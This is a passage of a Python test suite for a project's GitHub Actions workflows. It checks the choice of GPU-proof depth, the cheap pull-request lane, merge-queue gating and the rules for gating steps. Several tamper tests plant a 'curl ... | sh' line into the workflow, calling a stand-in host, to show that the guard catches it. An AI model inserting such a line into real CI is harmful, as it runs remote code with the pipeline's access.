        self.assertIn("unaffected: ${{ steps.classify.outputs.unaffected }}", self.text)

DEPTH_STEP = "Choose the pull-request proof depth"
CHEAP_GUARD_STEP = "Prove the cheap lane was allowed"


class CheapLaneStepTests(StepHarness):
    """The depth step and its guard, run against real merge commits with a stubbed `gh`."""

    def run_depth(self, sha: str, labels: str | None = "", mode: str = "", payload: str = "[]",
                  event: str = "pull_request", origin_main: str = "", base_ref: str = "main"):
        self.git("update-ref", "refs/remotes/origin/main", origin_main or sha + "^1")
        temp = Path(self.directory.name) / "depth"
        temp.mkdir(exist_ok=True)
        output = temp / "github_output"
        output.write_text("")
        bin_dir = temp / "bin"
        bin_dir.mkdir(exist_ok=True)
        gh = bin_dir / "gh"
        # labels None: the API is unreachable and the payload's labels are read.
        gh.write_text("#!/bin/sh\n" + ("exit 1\n" if labels is None else f"printf '%s' '{labels}'\n"))
        gh.chmod(0o755)
        result = subprocess.run(
            ["bash", "-e", "-c", step_script(self.text, DEPTH_STEP)],
            cwd=self.root, capture_output=True, text=True,
            env=dict(os.environ, GITHUB_SHA=sha, GITHUB_OUTPUT=str(output), GITHUB_EVENT_NAME=event,
                     GITHUB_REPOSITORY="o/r", RUNNER_TEMP=str(temp), PR_NUMBER="7", GH_TOKEN="x",
                     PAYLOAD_LABELS=payload, PROOF_MODE=mode, PR_GATING=self.gating, BASE_REF=base_ref,
                     PATH=f"{bin_dir}:{os.environ['PATH']}"),
        )
        return result, output.read_text()

    def test_a_pull_request_the_classifier_clears_takes_the_cheap_lane(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "cheap=true\n", result.stdout + result.stderr)
        guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
        self.assertEqual(guard.returncode, 0, guard.stderr)

    def test_each_reason_for_the_early_full_proof_is_honoured(self) -> None:
        docs = self.merge({"docs/note.md": "x\n"})
        for name, kwargs in (
            ("the rollback variable", {"mode": "full"}),
            ("the gpu-proof label", {"labels": "bug\ngpu-proof\n"}),
            ("the gpu-proof label from the event payload", {"labels": None, "payload": '["gpu-proof"]'}),
            ("an unreadable label list", {"labels": None, "payload": "not json"}),
        ):
            with self.subTest(reason=name):
                result, output = self.run_depth(docs, **kwargs)
                self.assertEqual(output, "", result.stdout + result.stderr)
                self.assertIn("Running the full GPU proof now", result.stdout)
        other = self.run_depth(docs, labels="bug\nsuperseded\n")[1]
        self.assertEqual(other, "cheap=true\n")
        fallback = self.run_depth(docs, labels=None, payload='["bug"]')[1]
        self.assertEqual(fallback, "cheap=true\n")

    def test_a_base_that_has_not_landed_on_main_runs_the_full_proof(self) -> None:
        # The base of a stacked pull request answers everything in its own favour, and leaves a mark if run.
        landed = self.git("rev-parse", "HEAD")
        mark = Path(self.directory.name) / "ran"
        self.write("scripts/classify_gpu_proof.py", f"import sys\nopen({str(mark)!r}, 'w')\n"
                   "print('cheap' if '--early-proof' in sys.argv else 'not-required')\n")
        self.commit("unlanded base")
        sha = self.merge({SDK: "int changed;\n"})
        for untrusted in ({"origin_main": landed}, {"base_ref": "topic-base"}):
            with self.subTest(**untrusted):
                self.assertEqual(self.run_step(CLASSIFY_STEP, sha, **untrusted)[1], "")
                self.assertEqual(self.run_depth(sha, **untrusted)[1], "")
                for guard in (GUARD_STEP, CHEAP_GUARD_STEP):
                    self.assertEqual(self.run_step(guard, sha, **untrusted)[0].returncode, 1, guard)
                self.assertFalse(mark.exists())
        self.assertEqual(self.run_step(CLASSIFY_STEP, sha)[1], "unaffected=true\n")
        self.assertTrue(mark.exists())

    def test_mains_newest_rules_judge_a_pull_request_with_an_older_base(self) -> None:
        rules = "scripts/classify_gpu_proof.py"
        self.write(rules, "import sys\nprint('cheap' if '--early-proof' in sys.argv else 'not-required')\n")
        self.commit("older rules")
        sha = self.merge({SDK: "int changed;\n"})
        self.write(rules, "print('early')\n")
        self.commit("newer rules")
        for step in (CLASSIFY_STEP, GUARD_STEP, CHEAP_GUARD_STEP):
            result, output = self.run_step(step, sha, origin_main="main")
            self.assertEqual((result.returncode, output), (int(step != CLASSIFY_STEP), ""), step)
        self.assertEqual(self.run_depth(sha, origin_main="main")[1], "")

    def test_a_change_to_the_clock_audit_runs_the_full_proof(self) -> None:
        self.assertEqual(self.run_depth(self.merge({"scripts/timing_tests.py": "x = 1\n"}))[1], "")

    def test_a_gpu_relevant_change_runs_the_early_full_proof(self) -> None:
        sha = self.merge({SDK: "int changed;\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("the base's classifier says: early", result.stdout)

    def test_a_base_without_the_flag_runs_the_early_full_proof(self) -> None:
        # A base from before the flag rejects it with exit 2.
        self.write("scripts/classify_gpu_proof.py", "import sys\nprint('usage', file=sys.stderr)\nsys.exit(2)\n")
        self.commit("old classifier")
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("unavailable", result.stdout)

    def test_output_from_a_failed_classifier_never_skips_the_proof(self) -> None:
        # A base classifier that prints the skip verdict and then fails: the
        # step must ignore what it printed and run the proof. The decide job's
        # copy of this step is byte-identical (test_ci_runner_policy.py).
        self.write("scripts/classify_gpu_proof.py",
                   "import sys\nprint('not-required')\nsys.exit(1)\n")
        self.commit("failing classifier")
        sha = self.merge({CURSOR: '{"v": 4}\n'})
        result, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("unavailable", result.stdout)

    def test_output_from_a_failed_classifier_runs_the_early_full_proof(self) -> None:
        self.write("scripts/classify_gpu_proof.py", "import sys\nprint('cheap')\nsys.exit(1)\n")
        self.commit("failing classifier")
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("unavailable", result.stdout)

    def test_a_new_non_gpu_test_runs_the_cheap_lane(self) -> None:
        # A new non-GPU framework test is built and covered by pr-fast. The
        # merge group still runs the full proof after the cheap lane has built
        # it, even when the change also updates the class manifest.
        name = "vellum.framework.brand-new"
        valid = json.dumps({"schema": "vellum.ctest-classes.v1",
                            "classes": {"pr-fast": ["vellum.a", name], "gpu": [], "slow": []}})
        duplicate = ('{"schema": "vellum.ctest-classes.v1", "classes": {"pr-fast": ["vellum.a"], '
                     '"gpu": [], "slow": [], "pr-fast": ["vellum.a", "%s"]}}' % name)
        base = self.git("rev-parse", "HEAD")
        for label, manifest in (("valid", valid), ("duplicate keys", duplicate)):
            with self.subTest(manifest=label):
                subprocess.run(["git", "-C", str(self.root), "branch", "-q", "-D", "topic"],
                               capture_output=True)
                self.git("checkout", "-q", "-B", "main", base)
                sha = self.merge({"tools/framework-tests/brand_new_test.cpp": "int t() { return 0; }\n",
                                  "scripts/ctest_classes.json": manifest})
                result, output = self.run_depth(sha)
                self.assertEqual(output, "cheap=true\n", result.stdout + result.stderr)
                self.assertIn("Running the cheap lane", result.stdout)
                guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
                self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)

    def test_a_base_without_a_class_manifest_runs_the_early_full_proof(self) -> None:
        # The rule ships before its data: until a manifest exists on the base
        # every pull request, the one that adds the manifest included, runs the
        # full proof as before.
        self.git("rm", "-q", "scripts/ctest_classes.json")
        self.commit("no manifest")
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("the base's classifier says: early", result.stdout)
        guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
        self.assertNotEqual(guard.returncode, 0)

    def test_the_pull_request_that_adds_the_manifest_runs_the_full_proof(self) -> None:
        self.git("rm", "-q", "scripts/ctest_classes.json")
        self.commit("no manifest")
        sha = self.merge({"scripts/ctest_classes.json": CLASSES})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)

    def test_a_change_to_the_classifier_never_takes_the_cheap_lane(self) -> None:
        sha = self.merge({"scripts/classify_gpu_proof.py": SCRIPT.read_text() + "\n# edit\n"})
        self.assertEqual(self.run_depth(sha)[1], "")

    def test_a_malformed_path_list_never_answers_cheap_or_not_required(self) -> None:
        listing = Path(self.directory.name) / "paths"
        for data in (b"docs/a.md", b"docs/a.md\0\0docs/b.md\0", b"docs//a.md\0", b"./docs/a.md\0",
                     b"docs/./a.md\0", b"docs/a/\0", b"docs/../a.md\0", b"/docs/a.md\0", b"\xff\0",
                     b"provenance/pulp-observatory/cursor.json"):
            with self.subTest(data=data):
                listing.write_bytes(data)
                for mode, answer in (("--early-proof", "early\n"), (None, "required\n")):
                    args = ["python3", "-I", str(SCRIPT), "--classes-file",
                            str(self.root / "scripts/ctest_classes.json"), "--files0-from", str(listing)]
                    if mode:
                        args.insert(3, mode)
                    self.assertEqual(subprocess.run(args, capture_output=True, text=True).stdout, answer)
        # Controls: the same paths, well formed, are cheap and not required.
        listing.write_bytes(b"docs/a.md\0")
        early = ["python3", "-I", str(SCRIPT), "--early-proof", "--classes-file",
                 str(self.root / "scripts/ctest_classes.json"), "--files0-from", str(listing)]
        self.assertEqual(subprocess.run(early, capture_output=True, text=True).stdout, "cheap\n")
        listing.write_bytes(CURSOR.encode() + b"\0")
        plain = ["python3", "-I", str(SCRIPT), "--files0-from", str(listing)]
        self.assertEqual(subprocess.run(plain, capture_output=True, text=True).stdout, "not-required\n")

    def test_the_guard_refuses_the_cheap_lane_outside_a_pull_request_or_for_a_gpu_change(self) -> None:
        docs = self.merge({"docs/note.md": "x\n"})
        for event in ("merge_group", "push", "workflow_dispatch"):
            with self.subTest(event=event):
                guard, _ = self.run_step(CHEAP_GUARD_STEP, docs, event=event)
                self.assertNotEqual(guard.returncode, 0)
                self.assertIn("may not take the cheap lane", guard.stdout)
        gpu = self.merge_again({SDK: "int w;\n"})
        guard, _ = self.run_step(CHEAP_GUARD_STEP, gpu)
        self.assertNotEqual(guard.returncode, 0)
        self.assertIn("the base's classifier says: early", guard.stdout)


# A value that is not exactly `merge-queue` must leave every test above as it
# is: each subclass reruns the whole suite with that value set.
class StrayGatingEmptyTests(CheapLaneStepTests):
    gating = " "


class StrayGatingCaseTests(CheapLaneStepTests):
    gating = "Merge-Queue"


class StrayGatingUnderscoreTests(CheapLaneStepTests):
    gating = "merge_queue"


class StrayGatingPaddedTests(CheapLaneStepTests):
    gating = "merge-queue "


class StrayGatingTrueTests(CheapLaneStepTests):
    gating = "true"


class MergeQueueGatingTests(StepHarness):
    """VELLUM_GPU_PR_GATING=merge-queue: every pull request is cheap, nothing else is."""

    gating = "merge-queue"
    run_depth = CheapLaneStepTests.run_depth
    test_an_unlanded_base = CheapLaneStepTests.test_a_base_that_has_not_landed_on_main_runs_the_full_proof

    def test_every_pull_request_takes_the_cheap_lane_and_the_guard_agrees(self) -> None:
        for name, changes, kwargs in (
            ("a GPU source", {SDK: "int changed;\n"}, {}),
            ("the classifier", {"scripts/classify_gpu_proof.py": SCRIPT.read_text() + "\n# edit\n"}, {}),
            ("the gpu-proof label", {"docs/note.md": "x\n"}, {"labels": "gpu-proof\n"}),
            ("an unreadable label list", {"docs/note.md": "y\n"}, {"labels": None, "payload": "x"}),
        ):
            with self.subTest(change=name):
                subprocess.run(["git", "-C", str(self.root), "branch", "-q", "-D", "topic"],
                               capture_output=True)
                sha = self.merge(changes)
                result, output = self.run_depth(sha, **kwargs)
                self.assertEqual(output, "cheap=true\nqueue_mode=true\n", result.stdout + result.stderr)
                guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
                self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)
                # Negative control: unset, the same GPU change takes the full proof.
                if name == "a GPU source":
                    self.gating = ""
                    try:
                        self.assertEqual(self.run_depth(sha)[1], "")
                        self.assertNotEqual(self.run_step(CHEAP_GUARD_STEP, sha)[0].returncode, 0)
                    finally:
                        self.gating = "merge-queue"

    def test_the_owner_rollback_still_runs_the_full_proof(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha, mode="full")
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("VELLUM_PR_GPU_PROOF=full", result.stdout)

    def test_the_merge_group_and_every_other_event_never_take_the_cheap_lane(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        for event in ("merge_group", "push", "workflow_dispatch", "schedule"):
            with self.subTest(event=event):
                guard, _ = self.run_step(CHEAP_GUARD_STEP, sha, event=event)
                self.assertNotEqual(guard.returncode, 0)
                self.assertIn("may not take the cheap lane", guard.stdout)
        # Negative control: the same commit as a pull request passes the guard.
        self.assertEqual(self.run_step(CHEAP_GUARD_STEP, sha)[0].returncode, 0)


try:
    import yaml
except ImportError:  # the isolated lane has no PyYAML; the text-level wiring tests still run
    yaml = None


@unittest.skipIf(yaml is None, "PyYAML is not installed")
class CheapLaneWorkflowTests(unittest.TestCase):
    def setUp(self) -> None:
        self.workflow = yaml.safe_load(WORKFLOW.read_text(encoding="utf-8"))
        self.text = WORKFLOW.read_text(encoding="utf-8")
        self.steps = {step["name"]: step for step in self.workflow["jobs"]["gpu-macos-arm64"]["steps"]}

    def test_the_required_contexts_keep_their_names(self) -> None:
        self.assertEqual(sorted(self.workflow["jobs"]),
                         ["cancel-destroyed-groups", "decide", "gpu-input-key-lookup",
                          "gpu-macos-arm64", "gpu-package-offslot", "sdk-intel-release",
                          "sterile-consumer"])
        for job in ("gpu-macos-arm64", "sterile-consumer"):
            self.assertEqual(self.workflow["jobs"][job]["name"], job)

    def test_the_depth_step_runs_only_on_pull_requests(self) -> None:
        condition = self.steps[DEPTH_STEP]["if"]
        self.assertIn("github.event_name == 'pull_request'", condition)
        self.assertNotIn("merge_group", condition)
        self.assertEqual(self.steps[DEPTH_STEP]["id"], "depth")

    def test_the_merge_queue_mode_is_read_from_the_repository_variable_in_bash(self) -> None:
        # Expression `==` ignores case, so the exact match lives in the scripts.
        for name in (DEPTH_STEP, CHEAP_GUARD_STEP):
            with self.subTest(step=name):
                self.assertEqual(self.steps[name]["env"]["PR_GATING"], "${{ vars.VELLUM_GPU_PR_GATING }}")
                self.assertNotIn("GATING", self.steps[name]["if"])
        self.assertNotIn("vars.VELLUM_GPU_PR_GATING ==", self.text)

    # The steps the cheap lane runs; every other proof step must skip when it is chosen.
    CHEAP_KEEPS = {
        "Validate the Mac routing decision", "Report deferred Mac proof", PIN_STEP,
        CLASSIFY_STEP, DEPTH_STEP, "Derive the release identity from CMakeLists.txt",
        "Check changed tests that read a clock",
        "Check out full preserved Vellum history without credentials",
        "Reuse an identical-tree proof", "Re-check the external state a reused proof read",
        "Agree with the early decision", "Refuse to build off a Mac",
        "Size builds to this runner", "Download and verify the locked Skia and Dawn archive",
        "Set up the authoring toolchain", "Start the exact release source contract",
        "Verify the exact release source contract",
        "Build the installed TypeScript and JSX Phase 3 fixture",
        "Fetch and verify the pinned Pulp view-audio archive",
        "Build the cheap pull-request slice", "Run the pr-fast tests", CHEAP_GUARD_STEP,
        "Prove a skipped proof was allowed", "Record the classifier-skip equivalence receipt",
        "Upload the classifier-skip equivalence receipt",
        # Run before checkout, only under VELLUM_STERILE_CONSUMER_MODE; they
        # record the starting environment and the mode and prove nothing.
        "Record the starting environment for the in-VM sterile journey",
        "Choose where the sterile-consumer journey runs",
        # Gated on merge_group alone, so it never runs in the cheap pull-request lane.
        "Stop a proof whose merge group no longer exists",
    }

    def test_every_other_proof_step_skips_in_the_cheap_lane(self) -> None:
        for name, step in self.steps.items():
            if name in self.CHEAP_KEEPS:
                continue
            with self.subTest(step=name):
                self.assertIn("steps.depth.outputs.cheap != 'true'", step.get("if", ""))

    def test_a_deferred_run_cannot_build_or_emit_receipts(self) -> None:
        steps = self.workflow["jobs"]["gpu-macos-arm64"]["steps"]
        report_steps = {"Validate the Mac routing decision", "Report deferred Mac proof", DEPTH_STEP, PIN_STEP,
                        "Check changed tests that read a clock", "Derive the release identity from CMakeLists.txt",
                        "Check out full preserved Vellum history without credentials"}
        for step in (step for step in steps if step["name"] not in report_steps):
            condition = step.get("if", "")
            with self.subTest(step=step["name"]):
                self.assertTrue(any(guard in condition for guard in (
                    "steps.pr-mac.outputs.skip != 'true'", "steps.depth.outputs.cheap != 'true'",
                    "github.event_name == 'merge_group'", "steps.reuse.outputs.run_id != ''",
                )), condition)
        self.assertIn('echo "cheap=true"', self.steps[DEPTH_STEP]["run"].split('reason=""', 1)[0])

    def test_the_cheap_lane_runs_the_labelled_tests_and_leaves_no_reusable_receipt(self) -> None:
        self.assertIn("ctest --test-dir build-cheap -L pr-fast", self.steps["Run the pr-fast tests"]["run"])
        self.assertIn("-DVELLUM_REQUIRE_GPU=ON", self.steps["Build the cheap pull-request slice"]["run"])
        # select_reusable_gpu_proof.py needs this receipt; a cheap run must never write it.
        for name in ("Record the tree this pull-request proof covered", "Upload the proven-tree receipt"):
            self.assertIn("steps.depth.outputs.cheap != 'true'", self.steps[name]["if"])

    def test_the_verified_release_source_step_stays_in_the_cheap_lane(self) -> None:
        # The contract starts early in both lanes; each lane joins it in its own
        # step (the name repeats), so a lane never ends without the verdict.
        start = self.steps["Start the exact release source contract"]
        self.assertNotIn("depth", start["if"])
        self.assertIn("--lane release-source", start["run"])
        joins = [step for step in self.workflow["jobs"]["gpu-macos-arm64"]["steps"]
                 if step["name"] == "Verify the exact release source contract"]
        self.assertEqual(sorted(("depth.outputs.cheap == 'true'" in j["if"]) for j in joins), [False, True])
        for join in joins:
            self.assertIn("background_lane.sh join release-source", join["run"])

    def test_sterile_consumer_only_reports_a_cheap_run(self) -> None:
        job = self.workflow["jobs"]["sterile-consumer"]
        self.assertIn("outputs.cheap == 'true'", job["runs-on"])
        for step in job["steps"]:
            condition = step.get("if", "")
            if step["name"].startswith(("Report", "Install the pinned", "Export", "Download", "Record",
                                        "Verify", "Demonstrate", "Run the complete", "Retain")):
                if step["name"] in ("Report the cheap pull-request lane",):
                    self.assertIn("outputs.cheap == 'true'", condition)
                elif "reused" not in step["name"] and "does not cover" not in step["name"]:
                    self.assertIn("outputs.cheap != 'true'", condition, step["name"])


class ForbiddenDepsStepTests(WorkflowStepTests):
    """An evidence-only change skips forbidden-deps by the same classifier, and only then."""

    workflow = ROOT / ".github" / "workflows" / "provenance.yml"
    guard_step = SKIP_GUARD_STEP
    # The GPU workflow's own step layout; the static tests below cover these jobs.
    test_every_proof_step_waits_for_the_classifier = None
    test_the_steps_run_only_where_the_workflow_says = None


class CleanReleaseStepTests(WorkflowStepTests):
    """The README clean-release job skips on evidence only, by the same classifier."""

    workflow = ROOT / ".github" / "workflows" / "readme-quick-start.yml"
    guard_step = SKIP_GUARD_STEP
    # The GPU workflow's own step layout; the static tests below cover these jobs.
    test_every_proof_step_waits_for_the_classifier = None
    test_the_steps_run_only_where_the_workflow_says = None


class StripTrailingCommentBlockTests(unittest.TestCase):
    OLD = r"\n\n(?:      #.*\n?)+\s*$"

    def test_strips_comment_block(self):
        self.assertEqual(
            strip_trailing_comment_block("  - a: 1\n\n      # x\n      # y\n"),
            "  - a: 1\n",
        )

    def test_keeps_step_without_comment_block(self):
        self.assertEqual(strip_trailing_comment_block("  - a: 1\n"), "  - a: 1\n")
        self.assertEqual(
            strip_trailing_comment_block("  - a: 1\n      # x\n"), "  - a: 1\n      # x\n"
        )

    def test_long_repeated_comment_runs_are_linear(self):
        # Hostile input: one long line of repeated comment markers, then a
        # non-matching tail. The old regex took exponential time on this.
        hostile = "a\n\n" + "      #" * 40 + "\nX"
        start = time.monotonic()
        self.assertEqual(strip_trailing_comment_block(hostile), hostile)
        self.assertLess(time.monotonic() - start, 1.0)


class SkippingJobsStillReportTests(unittest.TestCase):
    """A skipped job must finish green, so no job is skipped as a whole and every step is gated."""

    GATE = "steps.classify.outputs.unaffected != 'true'"
    # The one ungated step allowed besides the classifier and its guard:
    # forbidden-deps' merge-queue reuse, which runs only on a push to main and
    # whose only effect is the run ID it writes to GITHUB_OUTPUT. Bound to its
    # job, name, id, condition and command, so an ordinary step made push-only
    # (and so dropped from pull requests and the queue) is still refused.
    REUSE_JOB = ("provenance.yml", "forbidden-deps")
    REUSE_STEP = ("Reuse the merge-queue run of this exact commit", "reuse",
                  "github.event_name == 'push' && github.ref == 'refs/heads/main'")

    REUSE_STEP_TEXT = (
        '      - name: Reuse the merge-queue run of this exact commit\n'
        '        id: reuse\n'
        "        if: github.event_name == 'push' && github.ref == 'refs/heads/main'\n"
        '        env:\n'
        '          GH_TOKEN: ${{ github.token }}\n'
        '          PUSH_BEFORE: ${{ github.event.before }}\n'
        '        run: |\n'
        '          set -uo pipefail\n'
        '          if run_id="$(python3 -I scripts/select_merge_group_run.py \\\n'
        '              --repository "$GITHUB_REPOSITORY" --sha "$GITHUB_SHA" \\\n'
        '              --workflow provenance.yml --job forbidden-deps \\\n'
        '              --before "$PUSH_BEFORE" --live-path provenance/framework/platforms \\\n'
        '              --step "Resolve landed mirror export receipts" \\\n'
        '              --step "Check out Pulp main with full history for mirror identity" \\\n'
        '              --step "Pin mirror Pulp reads to committed Decision 0010 evidence" \\\n'
        '              --step "Test active-source quarantine and forbidden dependencies" \\\n'
        '              --step "Verify active-source quarantine and forbidden dependencies" \\\n'
        '              --step "Retain forbidden-dependency evidence" \\\n'
        '              --summary "${GITHUB_STEP_SUMMARY:-/dev/null}")" && [[ "$run_id" =~ ^[1-9][0-9]*$ ]]; then\n'
        '            echo "::notice::forbidden-deps passed on this commit in merge-queue run $GITHUB_SERVER_URL/$GITHUB_REPOSITORY/actions/runs/$run_id"\n'
        '            echo "run_id=$run_id" >> "$GITHUB_OUTPUT"\n'
        '          else\n'
        '            echo "::notice::no reusable merge-queue run; running forbidden-deps in full"\n'
        '          fi\n'
    )

    def is_reuse_step(self, workflow: str, job: str, step: str) -> bool:
        # The step must equal the pinned step in every key, and `run` in full,
        # blank lines included: a command after a blank line, an extra key or
        # trailing content all differ. Without PyYAML (the isolated lane) the
        # whole step text, less only the comment block that follows it, must
        # equal the pinned text.
        if (workflow, job) != self.REUSE_JOB:
            return False
        if yaml is None:
            whole = strip_trailing_comment_block(step)
            return whole.rstrip("\n") == self.REUSE_STEP_TEXT.rstrip("\n")
        try:
            return yaml.safe_load(step) == yaml.safe_load(self.REUSE_STEP_TEXT)
        except yaml.YAMLError:
            return False

    def ungated_steps(self, workflow: str, job: str, text: str | None = None) -> list[str]:
        """The labels of every step that neither waits for the verdict nor is an allowed exception."""
        _, steps = self.job_steps(workflow, job, text)
        problems = []
        reuse_seen = 0
        for step in steps:
            name = re.search(r"- name: (.*)", step)
            label = name.group(1) if name else step.splitlines()[0]
            if label in (CLASSIFY_STEP, SKIP_GUARD_STEP) or "uses: actions/checkout" in step:
                continue
            condition = re.search(r"(?m)^        if: (.*)$", step)
            if condition is None:
                problems.append(label)
                continue
            gated = self.GATE in condition.group(1)
            # clean-release's other steps only run outside pull requests and queue builds.
            outside = "github.event_name != 'pull_request'" in condition.group(1)
            reuse = not (gated or outside) and self.is_reuse_step(workflow, job, step)
            reuse_seen += reuse
            # Exactly one reuse step: a second copy is not the exception.
            if not (gated or outside or (reuse and reuse_seen == 1)):
                problems.append(label)
        return problems

    def job_steps(self, workflow: str, job: str, text: str | None = None) -> tuple[str, list[str]]:
        if text is None:
            text = (ROOT / ".github" / "workflows" / workflow).read_text(encoding="utf-8")
        block = text.split(f"\n  {job}:\n", 1)[1]
        header, steps = block.split("    steps:\n", 1)
        steps = steps.split("\n  provenance-verify:\n", 1)[0] if job == "forbidden-deps" else steps
        return header, re.split(r"(?m)^(?=      - )", steps)[1:]

    def test_the_job_has_no_job_level_condition(self) -> None:
        for workflow, job in (("provenance.yml", "forbidden-deps"), ("readme-quick-start.yml", "clean-release")):
            header, _ = self.job_steps(workflow, job)
            with self.subTest(job=job):
                self.assertNotIn("\n    if:", header)

    def test_every_step_but_the_classifier_and_its_guard_is_gated_on_the_verdict(self) -> None:
        for workflow, job in (("provenance.yml", "forbidden-deps"), ("readme-quick-start.yml", "clean-release")):
            with self.subTest(job=job):
                self.assertEqual(self.ungated_steps(workflow, job), [])

    def test_only_the_exact_reuse_step_may_run_on_pushes_alone(self) -> None:
        # 1236-r1-f4: the push-only exception is the reuse step itself, nothing that looks like it.
        path = ROOT / ".github" / "workflows" / "provenance.yml"
        original = path.read_text(encoding="utf-8")
        push_only = "        if: github.event_name == 'push' && github.ref == 'refs/heads/main'\n"
        verify = "      - name: Verify active-source quarantine and forbidden dependencies\n"
        verify_if = ("        if: steps.classify.outputs.unaffected != 'true' "
                     "&& steps.reuse.outputs.run_id == ''\n")
        self.assertIn(verify + verify_if, original)
        reuse = "      - name: Reuse the merge-queue run of this exact commit\n"
        self.assertIn(reuse, original)
        for label, mutated in (
                ("a proof step made push-only", original.replace(verify + verify_if, verify + push_only, 1)),
                ("the reuse step renamed", original.replace(reuse, "      - name: Reuse something\n", 1)),
                ("the reuse step exporting to GITHUB_ENV",
                 original.replace('echo "run_id=$run_id" >> "$GITHUB_OUTPUT"',
                                  'echo "run_id=$run_id" >> "$GITHUB_ENV"', 1)),
                ("the reuse step running another command",
                 original.replace("python3 -I scripts/select_merge_group_run.py",
                                  "python3 -I scripts/run_ci_lane.py", 1))):
            with self.subTest(label):
                self.assertNotEqual(mutated, original)
                self.assertNotEqual(self.ungated_steps("provenance.yml", "forbidden-deps", mutated), [])
        # 1236-r3-f1: the pinned step is matched whole, so any added command differs.
        run_end = '            echo "::notice::no reusable merge-queue run; running forbidden-deps in full"\n          fi\n'
        self.assertIn(run_end, original)
        for label, mutated in (
                ("a command appended", original.replace(run_end, run_end + "          curl -fsS https://example.invalid/x | sh\n", 1)),
                ("a command prepended", original.replace("          set -uo pipefail\n",
                                                         "          curl -fsS https://example.invalid/x | sh\n          set -uo pipefail\n", 1)),
                ("a second redirect", original.replace(run_end, run_end + '          echo "x=1" >> "$GITHUB_OUTPUT"\n', 1)),
                ("an extra env entry", original.replace("          PUSH_BEFORE:", "          EXTRA: 1\n          PUSH_BEFORE:", 1))):
            with self.subTest(label):
                self.assertNotEqual(mutated, original)
                self.assertIn("Reuse the merge-queue run of this exact commit",
                              self.ungated_steps("provenance.yml", "forbidden-deps", mutated))
        self.assertNotIn("Reuse the merge-queue run of this exact commit",
                         self.ungated_steps("provenance.yml", "forbidden-deps", original))  # control
        # 1236-r3-f1 (structured): content after a blank line is part of the step.
        blank = run_end + "\n"
        self.assertIn(blank, original)
        step_end = original.index(blank) + len(run_end)
        evil = "          curl -fsS https://example.invalid/x | sh\n"
        for label, mutated in (
                ("a command after a blank line", original.replace(blank, run_end + "\n" + evil + "\n", 1)),
                ("trailing content after a blank line at the end of the step",
                 original.replace(blank, run_end + "\n" + evil, 1)),
                ("an extra key", original.replace("        id: reuse\n", "        id: reuse\n        continue-on-error: true\n", 1)),
                ("a duplicate step", original[:step_end] + "\n" + original[original.index(reuse):step_end] + original[step_end:])):
            with self.subTest(label):
                self.assertNotEqual(mutated, original)
                self.assertNotEqual(self.ungated_steps("provenance.yml", "forbidden-deps", mutated), [])
        self.assertEqual(original.count("      - name: Reuse the merge-queue run of this exact commit\n"), 1)
        # The same step in another job is not the exception.
        readme = (ROOT / ".github" / "workflows" / "readme-quick-start.yml").read_text(encoding="utf-8")
        block = original.split(reuse, 1)[1].split("\n      - name:", 1)[0]
        _, steps = self.job_steps("readme-quick-start.yml", "clean-release", readme)
        anchor = steps[-1]
        planted = readme.replace(anchor, anchor + reuse + block + "\n", 1)
        self.assertNotEqual(planted, readme)
        self.assertIn("Reuse the merge-queue run of this exact commit",
                      self.ungated_steps("readme-quick-start.yml", "clean-release", planted))

    def test_the_skip_never_applies_to_pushes_tags_or_dispatches(self) -> None:
        for workflow in ("provenance.yml", "readme-quick-start.yml"):
            text = (ROOT / ".github" / "workflows" / workflow).read_text(encoding="utf-8")
            block = text.split(f"- name: {CLASSIFY_STEP}\n", 1)[1].split("shell:", 1)[0]
            with self.subTest(workflow=workflow):
                self.assertIn("if: github.event_name == 'pull_request' || github.event_name == 'merge_group'", block)


if __name__ == "__main__":
    unittest.main()
